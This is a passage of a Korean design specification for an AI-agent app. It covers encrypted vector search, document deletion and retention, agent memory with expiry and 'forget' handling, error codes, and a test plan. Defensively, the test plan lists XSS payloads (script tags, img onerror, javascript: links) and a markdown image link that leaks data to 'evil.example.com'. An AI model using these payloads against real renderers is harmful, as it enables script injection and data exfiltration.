	WorkspaceID         ids.WorkspaceID
	SourceKind          string // "document" | "memory"
	SourceID            ids.OpaqueID
	SourceConnectionIDs []ids.ConnectionID
	ViewerAccountIDs    []ids.AccountID // nil이면 workspace 전체 허용, 값 있으면 교집합 필수(SR-33)
	Grade               string
	Provenance          []string // 자료 문서는 항상 ["external"] (OD-68)
	Suspicion           bool
	Text                string
	Embedding           []float32 // 선택(임베딩 제공자 미구성 시 nil -> 어휘 검색 폴백)
	IndexVersion        int
}

type SearchQuery struct {
	WorkspaceID      ids.WorkspaceID
	RequesterID      ids.AccountID
	CollectionIDs    []ids.CollectionID // nil이면 권한 허용 전체
	SourceKinds      []string           // ["document"] | ["memory"] | 둘 다
	QueryText        string
	QueryEmbedding   []float32 // nil이면 순수 어휘 검색
	TopK             int       // 기본 8
	ExcludeSuspicion bool      // 기본 true
	Now              time.Time // 만료된 24시간 임시 첨부 즉시 제외용
}

type SearchHit struct {
	ChunkID      ids.ChunkID
	SourceKind   string
	SourceID     ids.OpaqueID
	Text         string
	Score        float64
	Grade        string
	Provenance   []string
	CosineScore  float64
	LexicalScore float64
}

// VectorIndex는 앱 내 암호화 검색(M0)과 DB 확장(pgvector) 간 교체 경계를 숨긴다(OD-169).
type VectorIndex interface {
	UpsertChunks(ctx context.Context, wsID ids.WorkspaceID, chunks []ChunkRecord) error
	Search(ctx context.Context, q SearchQuery) ([]SearchHit, error)
	DeleteBySource(ctx context.Context, wsID ids.WorkspaceID, sourceKind string, sourceID ids.OpaqueID) (int64, error)
	DeleteByConnection(ctx context.Context, wsID ids.WorkspaceID, connID ids.ConnectionID) (int64, error)
}
```

#### `EncryptedAppVectorIndex` 동작 순서 (M0, `ADR-037`, `OD-167`, `OD-169`)

1. **DB 1차 권한·범위 필터링 (`SR-33`, `TH-21`)**: `app.index_chunk`(`E-110`)에서 `FORCE RLS`(`workspace_id = ctx.workspace_id()`)와 `viewer_account_ids IS NULL OR viewer_account_ids @> ARRAY[$requester]`(GIN 인덱스 `index_chunk_ix3`), `suspicion = false`, 그리고 만료된 임시 문서 제외 조건으로 후보 행의 `(id, wrapped_dek, key_version, body)`만 읽는다.
2. **배치 DEK 풀기 (`OD-167`)**: 후보 행들의 `wrapped_dek` 목록을 `keys` 배치 풀기 RPC 1회로 묶어 복호화해 N+1 UDS 왕복 병목을 제거한다.
3. **앱 내 하이브리드 채점 및 즉시 메모리 소거**:
   - 복호화된 조각의 `text`와 `embedding`(`float32` 슬라이스)으로 `score = 0.65 * cosine(qVec, cVec) + 0.35 * bm25(qTokens, cTokens)`를 계산한다(임베딩이 없으면 `bm25` 100% 폴백).
   - 상위 `TopK` 결과만 복사한 뒤 후보 평문 바이트 슬라이스를 `clear()`로 즉시 0 덮어쓰기한다.
4. **검증 기준 (`SP-02`)**: workspace 1개에 1,536차원 float32 조각 100,000건 적재 후 배치 DEK 복호화 및 Top-K 검색 지연을 `SP-02` 벤치마크로 실측한다. 합격 기준(p95 `<= 250 ms`, 메모리 피크 `<= 512 MiB`)을 초과하면 `VectorIndex` 구현만 `PgVectorIndex`로 교체한다(`ADR-037`).

### 5.3 출처 고정, 24시간 임시 첨부, 즉시 물리 삭제 (`OD-68`, `OD-96`, `QA-18`, `OD-127`, `OD-144`)

- **출처 항상 `external` (`OD-68`, `OD-37`)**: 사용자가 직접 업로드한 문서라도 `E-109.provenance = ARRAY['external']`과 `E-110.provenance = ARRAY['external']`을 강제한다. 업로더 계정 ID는 `body.origin`에만 남기며 지시 권한을 절대 부여하지 않는다(`F-908`).
- **`D-C3` 문서 확인 (`OD-144`)**: `GP-9` 검사에서 `D-C3`로 분류되면 저장 전 사용자에게 `"민감한 정보는 직접 지울 때까지 보관되며 지우면 즉시 완전히 삭제돼요"` 확인을 받고, 고유식별정보 원문은 종류 표시로 치환한다(`DP-30`).
- **24시간 임시 대화 첨부 (`OD-96`, `OD-162`)**: 대화에 첨부된 파일은 `temporary: true`, `delete_after = now + 24h`로 저장한다. 이어지는 대화에서 참조되면 `delete_after`를 마지막 사용 시각 + 24시간으로 갱신한다. `now >= delete_after`가 되면 `CP-13` 하루 1회 정리 전이라도 검색·조회 쿼리에서 즉시 제외한다(`OD-162`).
- **즉시 물리 삭제 (`QA-18`, `OD-127`, `OD-131`, `SR-64`)**: 사용자가 문서 삭제를 요청하면 단일 PostgreSQL 트랜잭션에서 (1) `app.index_chunk`(`E-110`) 행 삭제, (2) `app.c3_side_value`(`E-118`) 행 삭제, (3) `app.document`(`E-109`) 행 삭제, (4) `inst.deletion_ledger`(`E-115`, `D-94`) 추가를 원자적으로 커밋하고, 커밋 직후 CP-05 파일 저장소에서 원본 파일을 물리 언링크한다. 삭제 응답 직후 시작된 Run의 Context에 해당 조각이 포함되는 건수는 0건이다(`QA-18`).

### 5.4 소유 테이블과 PG 역할 (`CP-34`)

| 테이블 | 엔티티 | 범위 | 암호화 키 | PG 역할 권한 |
|---|---|---|---|---|
| `app.document_collection` | `E-108` | workspace | `E-18` workspace 데이터 키 | `core`(S,I,U,D), `retention`(s,D,M) |
| `app.document` | `E-109` | workspace | `E-18` + `E-118`(`D-C3`) | `core`(S,I,U,D), `retention`(s,D,M) |
| `app.index_chunk` | `E-110` | workspace | `E-18` + `E-118`(`D-C3`, 벡터 암호화 `ADR-037`) | `core`(S,I,U,D), `retention`(s,D,M) |

---

## 6. CP-35 기억 (`core`)

### 6.1 Go 패키지 구조 및 인터페이스

```text
internal/roles/core/internal/memory/
  service.go                  # F-906 자동 기억 쓰기, F-909 조회·수정·연장·만료, F-914 제3자 PII 분류
  write_guard.go              # F-907 GP-8 기억 저장 검사, 오염 격리(status=held), 자리표시자 무력화(OD-131)
  forget.go                   # F-913 대화 "잊어줘" 및 UI 잊기 공용 삭제 파이프라인(OD-28, OD-69)
  expiry.go                   # OD-67 출처·등급별 만료 계산기(Clock 주입 가능)
  store.go                    # CP-05 기반 app.memory_item(E-106), app.conversation_summary(E-107), E-118
```

```go
package memory

import (
	"context"
	"time"

	"github.com/0xmhha/duckduck/internal/lib/ids"
)

type SubjectKind string

const (
	SubjectSelf       SubjectKind = "self"
	SubjectThirdParty SubjectKind = "third_party" // F-914, OD-28, OD-66
)

type MemoryUsage string

const (
	UsageReference  MemoryUsage = "reference"
	UsagePreference MemoryUsage = "preference"
)

type WriteCandidate struct {
	WorkspaceID         ids.WorkspaceID
	AgentID             ids.AgentID
	RunID               ids.RunID
	Text                string
	Usage               MemoryUsage
	Subject             SubjectKind
	Provenance          []string           // "owner" | "external" | "model"
	SourceConnectionIDs []ids.ConnectionID // OD-52 연결 해제 연쇄용
	OriginRefIDs        []ids.OpaqueID     // 메시지/문서 원본 ID
}

type ForgetRequest struct {
	WorkspaceID ids.WorkspaceID
	AgentID     ids.AgentID
	ActorID     ids.AccountID
	MemoryIDs   []ids.MemoryID  // UI 선택 삭제 시 지정
	QueryText   string          // 대화 "잊어줘" 자연어 대상 매칭 시 지정(F-913)
	IncludeChat bool            // 대화 "잊어줘" 시 관련 대화 메시지 동시 삭제(OD-69)
}

type ForgetReceipt struct {
	DeletedMemoryIDs  []ids.MemoryID
	DeletedMessageIDs []ids.MessageID
	DeletedChunkCount int64
	RetainedNotice    string // OD-69: "실행 기록과 감사 로그는 보관 규칙에 따라 남아요" 고정 안내
}

type Clock interface {
	Now() time.Time
}

type Service interface {
	WriteFromRun(ctx context.Context, cand WriteCandidate) (MemoryItem, error)
	List(ctx context.Context, wsID ids.WorkspaceID, agentID ids.AgentID, filter ListFilter) ([]MemoryItem, error)
	ExtendRetention(ctx context.Context, wsID ids.WorkspaceID, memID ids.MemoryID, actorID ids.AccountID) (MemoryItem, error)
	Forget(ctx context.Context, req ForgetRequest) (ForgetReceipt, error)
}
```

### 6.2 자동 쓰기, 만료 규칙, 대화 `"잊어줘"`, 제3자 개인정보 (`OD-66`, `OD-67`, `OD-69`, `OD-70`, `OD-134`)

1. **자동 기억 쓰기 기본값 (`OD-70`, `OD-134`)**: 개인 workspace 에이전트는 `memory_auto_write = true`가 기본값이고, 팀 workspace는 `false`가 기본값이다.
2. **GP-8 저장 검사 및 오염 격리 (`F-907`, `TH-19`, `OD-131`, `DP-28`, `DP-30`)**:
   - 모든 `WriteCandidate`는 `guard` `GP-8`로 검사한다. 가드 무응답 시 저장하지 않는다(`SR-26`).
   - 숨은 지시·정책 우회 시도가 탐지되면 `status = 'held'`, `suspicion = true`로 격리 저장하고 `suspicious_memory_quarantined` 보통 알림을 발행한다. 격리된 기억은 Context에 절대 포함하지 않는다.
   - 고유식별정보·카드 번호·계좌 번호 원문과 `{{pii:...}}` 자리표시자는 종류 표시(`[카드 번호 가림]` 등)로 강제 치환한다(`F-900` 공통 규칙 5).
3. **출처·등급별 만료 계산 (`OD-67`, `Clock` 주입)**:

| 조건 | 기본 만료 기한 | 사용자 연장 (`"계속 기억"`) |
|---|---|---|
| `grade == "D-C3"` (최우선 적용) | `now + 30일` | 연장 가능(명시적 확인 후 +30일) |
| `provenance`에 `"external"` 포함 | `now + 30일` | 연장 가능 |
| `provenance == ["owner"]` 및 `D-C2` 이하 | `now + 180일` | 연장 가능 |
| `usage == "preference"` 및 `D-C2` 이하 | `now + 180일` | 연장 가능 |

   - `owner` 출처 기억이라도 Policy를 넘어설 수 없다(`OD-37`, `F-908`).
4. **대화 `"잊어줘"`와 UI 잊기 통합 (`F-913`, `OD-28`, `OD-69`, `QA-18`)**:
   - 대화에서 `"이거 잊어줘"` 또는 `"〇〇 기억 지워줘"` 의도가 감지되면 `Forget` 함수를 호출한다.
   - 단일 트랜잭션에서 대상 `app.memory_item`(`E-106`), 해당 기억 색인(`app.index_chunk`, `source_kind='memory'`), `app.c3_side_value`(`E-118`), 선택된 관련 대화 메시지(`E-100`)를 즉시 물리 삭제하고 `D-94` 삭제 장부에 기록한다.
   - 반환되는 `ForgetReceipt.RetainedNotice`를 대화 카드에 반드시 표시해 **Run 실행 기록과 감사 로그는 보관 규칙에 따라 남음**을 투명하게 알린다(`OD-69`).
5. **제3자 개인정보 기억 (`F-914`, `OD-28`, `OD-66`, `OD-72`)**:
   - 친구의 식이 제한 등 타인에 관한 기억은 `subject = "third_party"`와 최소 등급 `D-C2`를 부여한다(`OD-28`).
   - 타인의 건강·신념·정밀 위치 등 `D-C3` 민감 범주가 탐지되면 본인의 것과 동일하게 `grade = "D-C3"`로 상향하고 30일 만료와 `E-118` 곁 값 분리를 적용한다(`OD-66`).
   - 보안 센터·기억 관리 화면에서 `subject = "third_party"` 필터로 모아 보고 일괄 삭제할 수 있다. 제3자 직접 삭제 청구 경로는 `L-06` 검토 후 확장한다(`OD-72`).

### 6.3 소유 테이블과 PG 역할 (`CP-35`)

| 테이블 | 엔티티 | 범위 | 암호화 키 | PG 역할 권한 |
|---|---|---|---|---|
| `app.memory_item` | `E-106` | agent | `E-18` + `E-118`(`D-C3`) | `core`(S,I,U,D), `retention`(s,D,M) |
| `app.conversation_summary` | `E-107` | agent | `E-18` + `E-118`(`D-C3`) | `core`(S,I,U,D), `retention`(s,D,M) |

---

## 7. 실패 계약 요약 (Fail-Closed)

| 오류 코드 | 발생 CP | 조건 | 시스템 반응 |
|---|---|---|---|
| `ERR_GP7_UNVERIFIED_RENDER` | `CP-01` | GP-7 통과 표지 없는 응답 조각 수신 | 렌더링 거부 및 안전 오류 문구 표시(`SR-26`) |
| `ERR_SSE_GAP_EXCEEDED` | `CP-01` | `Last-Event-ID`가 outbox 24시간 보관 범위 이탈 | 스트림 재동기화 트리거 및 목록 전체 재조회(`ADR-008`) |
| `ERR_NOTIFY_INVALID_EVENT` | `CP-32` | `spec/registries/notification_events.json` 미등록 코드 또는 에이전트의 `urgent` 요청 | `unlisted_event(normal)`로 강등 또는 요청 거부 |
| `ERR_PUSH_KEY_INVALID` | `CP-32` | P-256 곡선 위가 아닌 Web Push 구독 공개 키(`ADR-011`) | 암호화 거부 및 구독 무효 표시 |
| `ERR_CONTEXT_HISTORY_FAILED` | `CP-33` | 대화 시작 Run에서 이전 대화 이력 로드 실패(`OD-141`) | Run 중단 및 사용자 재시도 안내 |
| `ERR_UPLOAD_INSPECTION_FAILED` | `CP-34` | `CP-25` 파일 검사 또는 `GP-9` 실패·타임아웃 | 파일·조각 저장 0건, 임시 파일 즉시 파기 |
| `ERR_EMBED_GP3_FAILED` | `CP-34` | 임베딩 호출 GP-3 차단 또는 실패(`OD-38`) | 외부 임베딩 0건, 문서 저장 실패 또는 어휘 전용 모드 명시 처리 |
| `ERR_MEMORY_GUARD_FAILED` | `CP-35` | `GP-8` 기억 저장 검사 무응답·오류(`SR-26`) | 기억 저장 0건 |

---

## 8. 요구사항·보안·품질 추적 표

| 항목 | 덮는 구성 요소 | 구현 메커니즘 |
|---|---|---|
| `QA-03` (Brain 저장 즉시 적용) | `CP-01` (+ `CP-18`) | `"저장하고 바로 적용"` 버튼 및 캐시 없는 최신 버전 조회 |
| `QA-05` (앱 닫아도 완료 알림) | `CP-01`, `CP-32` | SSE + `Last-Event-ID` 복구 + Web Push 슬롯(`low` 미발송) |
| `QA-10` (workspace 교차 접근 0건) | `CP-32`~`CP-35` | `FORCE RLS` + `viewer_account_ids` 필터 + `CP-05` 강제 문맥 |
| `QA-18` (지우면 즉시 색인·기억 제거) | `CP-33`, `CP-34`, `CP-35` | 단일 트랜잭션 원본+`E-110`+`E-118` 삭제 + `D-94` 장부 + 파일 물리 삭제 |
| `SR-19`, `SR-20`, `SR-23`, `SR-60` | `CP-01` | `SafeMarkdown` 외부 이미지 0건, 링크 전체 표시, 엄격 CSP, 출처 시각 분리 |
| `SR-61`, `SR-62` | `CP-01`, `CP-32` | 푸시 결정 버튼 금지, 10분 중복 억제·시간당 6회 상한 |
| `SR-30`~`SR-33`, `SR-64`, `SR-65` | `CP-33`, `CP-34`, `CP-35` | `GP-8` 기억 검사, `OD-67` 만료, `external` 고정, ACL 필터, 즉시 물리 삭제, `DP-30` |
| `DP-01`~`DP-03`, `DP-17`, `DP-18`, `DP-28`, `DP-30`, `DP-31` | `CP-32`~`CP-35` | 등급·출처 저장, workspace/계정 DEK, `E-118` 30일 분리, 암호화 벡터(`ADR-037`) |
| `R-15`, `R-18`, `WCAG 2.2 AA` | `CP-01`, `CP-32` | `#EE6600`+`#1A1613` 명암비 5.60:1, 44px 타깃, 키보드 조립, 0.7초 `"duck duck"` |

---

## 9. 검증 시험 계획

1. **`web/src/tokens/contrast.test.ts` (`design-tokens.md`, `WCAG 2.2 AA`)**: `tokens.json`의 라이트·다크 모든 본문 조합이 4.5:1 이상(`#EE6600` 위 `#1A1613` = 5.60:1), 비텍스트 요소가 3.0:1 이상임을 자동 계산해 검증한다.
2. **`web/src/markdown/SafeMarkdown.test.tsx` (`TH-04`, `TH-12`, `ADR-008`)**: `<script>`, `<img onerror>`, `![leak](https://evil.example.com/x?s=1)`, `[click](javascript:alert(1))`, 위장 승인 HTML 등 50종 페이로드에 대해 생성된 DOM 내 `<img>`, `<script>`, `<iframe>`, `javascript:` 링크 0건 및 외부 네트워크 요청 0건을 확인한다.
3. **`web/src/audio/duckduckSynth.test.ts` (`OD-15`, `OD-44`, `OD-155`)**: `duckduckSynth` 재생 길이가 0.7초(<3초)인지, `low`·방해 금지·10분 중복·시간당 6회 초과·대화 화면 열람 중·시험 실행에서 `sounded: false`인지 검증한다.
4. **`web/src/screens/AssemblyScreen.test.tsx` (`UX-S-03`, `WCAG 2.2 2.5.7`)**: 마우스 드래그 없이 키보드(`Space`, `ArrowUp`/`ArrowDown`, `Esc`)와 `"위로"`/`"아래로"` 버튼만으로 Priority를 변경하고 플랫폼 기본 가드 제거가 거부되는지 확인한다.
5. **`TestNotifyImportanceDedupeAndOutboxLock` (`F-710`, `F-714`, `OD-168`)**: 동시 10개 트랜잭션이 같은 계정에 알림을 쓸 때 `pg_advisory_xact_lock`으로 `Last-Event-ID` 누락 0건임을 확인하고, 10분 내 동일 사건 중복 억제와 방해 금지 후 요약 발송을 검증한다.
6. **`TestConversationC3ThirtyDayRedaction` (`OD-109`, `ADR-039`, `DP-30`)**: `D-C3` 포함 메시지 저장 시 `E-118`에 분리 저장되고 고유식별정보 원문은 0건이며, 30일 경과 정리 후 `E-118` 행이 물리 삭제되고 `E-100.c3_redacted_at`이 설정되는지 확인한다.
7. **`TestKnowledgeImmediateDeleteAndVectorSearch` (`QA-18`, `OD-68`, `OD-96`, `ADR-037`)**: 사용자 업로드 문서의 `provenance`가 항상 `external`인지, 24시간 만료 임시 첨부가 즉시 검색에서 빠지는지, 문서 삭제 직후 시작된 검색에서 0건 반환 및 DB `E-109`/`E-110`/디스크 파일 0건과 `D-94` 장부 기록을 검증한다. 또한 workspace 키 폐기 후 `E-110.body` 내 암호화 벡터가 복호화되지 않음을 확인한다.
8. **`TestMemoryAutoWriteExpiryForgetAndThirdParty` (`OD-66`, `OD-67`, `OD-69`, `OD-134`, `F-913`, `F-914`)**: `Clock` 모킹으로 `external` 30일 / `owner` 180일 / `D-C3` 30일 만료를 검증한다. 대화 `"잊어줘"` 호출이 UI 잊기와 동일한 물리 삭제 결과를 내고 `RetainedNotice`를 포함하는지, 제3자 건강 정보 기억이 `D-C3` 30일로 자동 승격되는지 확인한다.
